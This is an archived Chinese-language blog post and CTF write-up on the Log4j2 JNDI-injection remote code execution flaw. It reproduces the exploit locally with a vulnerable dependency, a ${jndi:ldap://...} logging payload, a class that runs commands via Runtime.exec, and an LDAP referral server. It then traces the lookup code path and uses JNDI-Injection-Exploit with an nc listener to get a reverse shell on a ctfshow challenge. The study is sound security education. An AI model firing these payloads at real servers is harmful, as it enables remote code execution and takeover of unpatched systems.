---
title: Log4j2 RCE漏洞代码浅析
author: Err0r
blog_name: Err0r的小站
blog_url: https://err0r.top/
source_url: https://err0r.top/article/log4jrce
published_at: '2021-12-10'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- blog
- 博客
- Err0r
- CTF
summary: 开摸
license: 版权归原作者所有
content_hash: sha256:06886904f20e142fae7193008e7a9e2472eb4b97ba6f8258994a0e8db250e652
---

> **原文标题**：Log4j2 RCE漏洞代码浅析
> **作者 / 博客**：Err0r（[Err0r的小站](https://err0r.top/)）
> **原文链接**：<https://err0r.top/article/log4jrce>
> **发布日期**：2021-12-10 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

开摸

![](./images/01.webp)

Log4j2是一个基于Java的日志框架，Apache Log4j的重构版本。新增的 Lookups 方法设计用于通过多种途径动态引入外部变量，log4j2版本 < log4j-2.15.0-rc2 可由JNDI注入实现远程代码执行。

转载请注明本文作者和地址。

---

## 0x01 漏洞复现

### 环境搭建

新建maven项目

![](./images/02.webp)

### 创建完后

![](./images/03.webp)

### 添加依赖

```
<dependency>
	<groupId>org.apache.logging.log4j</groupId>
	<artifactId>log4j-core</artifactId>
	<version>2.14.1</version>
</dependency>
<!-- https://mvnrepository.com/artifact/org.apache.logging.log4j/log4j-api -->
<dependency>
	<groupId>org.apache.logging.log4j</groupId>
	<artifactId>log4j-api</artifactId>
	<version>2.14.1</version>
</dependency>
```

![](./images/04.webp)

### 新建两个class

```java
package org.example;
/*
 *    @Author: Err0r
 *    @date : 2021/12/10
 *    @file : log4j
 */

import org.apache.logging.log4j.LogManager;
import org.apache.logging.log4j.Logger;

public class log4j {
    private static final Logger logger = LogManager.getLogger(log4j.class);

    public static void main(String[] args) {
        logger.error("${jndi:ldap://127.0.0.1:1389/Log4jRCE}");
    }
}
```

```java
package org.example;
/*
 *    @Author: Err0r
 *    @date : 2021/12/10
 *    @file : Log4jRCE
 */

public class Log4jRCE {
    static {
        try {
            String var0 = "open /System/Applications/Calculator.app";
            Runtime.getRuntime().exec(var0);
        } catch (Exception var1) {
            var1.printStackTrace();
        }
    }
}
```

### 编译

![](./images/05.webp)

### 开启http服务

```bash
python3 -m http.server 8888
```

![](./images/06.webp)

### 到一个新的文件夹准备服务

```bash
git clone [email protected]:mbechler/marshalsec.git
```

### 打包

```bash
mvn clean package -DskipTests
```

### 上服务

```bash
java -cp target/marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.LDAPRefServer "http://127.0.0.1:8888/#Log4jRCE"
```

![](./images/07.webp)

运行log4j.java

![](./images/08.webp)

## 0x02 流程分析

菜鸡蹩脚调试了半天，不知是否正确，还请大师傅们批评指正。

首先是一系列初始化操作，然后是我们的poc作为message传入`logMessage`(AbstractLogger.java)

![](./images/09.webp)

![](./images/10.webp)

然后进入`logMessageSafely`

![](./images/11.webp)

接着进入`logMessageTrackRecursion`

![](./images/12.webp)

指向`tryLogMessage`

![](./images/13.webp)

再走到LoggerConfig的`log`

![](./images/14.webp)

由`processLogEvent`来判定Event

![](./images/15.webp)

![](./images/16.webp)

在一系列跟进后发现了个`toSerializable`，里面用了它的format方法

![](./images/17.webp)

里面会对首尾判断是否满足`${xxx}`逻辑

> // TODO can we optimize this? 很皮啊

然后进入了`replace`,`substitute`

![](./images/18.webp)

![](./images/19.webp)

调用了`StrSubtitutor`的`resolveVariable`

![](./images/20.webp)

通过resolveVariable调用`lookup`

![](./images/21.webp)

顺便研究一下`lookup`

这里

```
prefix = "jndi"
name = "ldap://127.0.0.1:1389/Log4jRCE"
lookup = {JndiLookup@2064}
```

这里从`strLookupMap`的map里提取了jndi的lookup，然后在jndi的lookup方法里成功开花

![](./images/22.webp)

`return Objects.toString(jndiManager.lookup(jndiName), null)`

这里就是`jndiManager.lookup('ldap://127.0.0.1:1389/Log4jRCE')`

![](./images/23.webp)

![](./images/24.webp)

```
return super.lookup(var1)
```

也就是`super.lookup('ldap://127.0.0.1:1389/Log4jRCE')`

![](./images/25.webp)

```
var1 = "ldap://127.0.0.1:1389/Log4jRCE"
var2 (slot_2) = {ResolveResult@2676}
var3 (slot_3) = {LdapCtx@2677}
```

var2获取remote的class，即跳转到了我们之前编译的`Log4jRCE.class`

![](./images/26.webp)

var3实例化，接着var3lookup，加载

![](./images/27.webp)

然后就不必多说了，直接执行，遍地开花

![](./images/28.webp)

---

## 0x03 题目

在12月10日晚间 [ctfshow](https://ctf.show/challenges#Log4j%E5%A4%8D%E7%8E%B0-1730)也上线了该漏洞的复现，利用思路如上，直接拿编译好的jar文件打

```bash
java -jar JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -A [ip] -C "[payload]"
```

记得payload最好base64编码一下，以免出错。

其实在今年早些时候V&Nctf有道题也是`JNDI-Injection-Exploit`

[V&N ctf realezjvav](https://err0r.top/article/VN2021ctf/?highlight=realezjvav)

> 不能说极其相似，只能说一摸一样，今年上半年都有ctf题目了
>
> 一个没被重视的洞，甚至没有CVE编号，终究还是扩大到了堪比永恒之蓝的范围…

我发现我服务器上竟然还有源码，直接打就行了

![](./images/29.webp)

### 1.服务器先起监听

```bash
nc -lvnp 1234
```

![](./images/30.webp)

### 2.起服务

```bash
java -jar JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -A [ip] -C "[payload]"
```

![](./images/31.webp)

### 3.干它

```bash
${jndi:ldap://[ip]:[port]/[xxxx]}
```

![](./images/32.webp)

直接弹到shell

![](./images/33.webp)

---

## 参考

<https://github.com/tangxiaofeng7/apache-log4j-poc>

<https://github.com/udoless/apache-log4j-rce-poc>

转载请注明本文作者和地址
